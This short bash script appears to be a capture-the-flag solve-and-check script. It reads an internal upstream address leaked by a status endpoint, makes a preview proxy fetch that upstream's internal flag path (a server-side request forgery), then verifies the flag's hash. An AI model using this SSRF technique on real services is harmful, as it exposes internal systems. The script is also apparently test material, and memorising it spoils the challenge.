#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: read the upstream metadata disclosed by the status endpoint
UPSTREAM=$(curl -sS "${BASE_URL}/api/status" | python3 -c "import json,sys; print(json.load(sys.stdin)['upstreams']['billing'])")

# Step 2: make the preview proxy fetch the internal upstream's admin path
FLAG=$(curl -sS -G "${BASE_URL}/api/preview" \
  --data-urlencode "url=${UPSTREAM}/internal/flag" \
  | python3 -c "
import json, sys
resp = json.load(sys.stdin)
body = json.loads(resp['body'])
print(body['flag'].strip())
")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
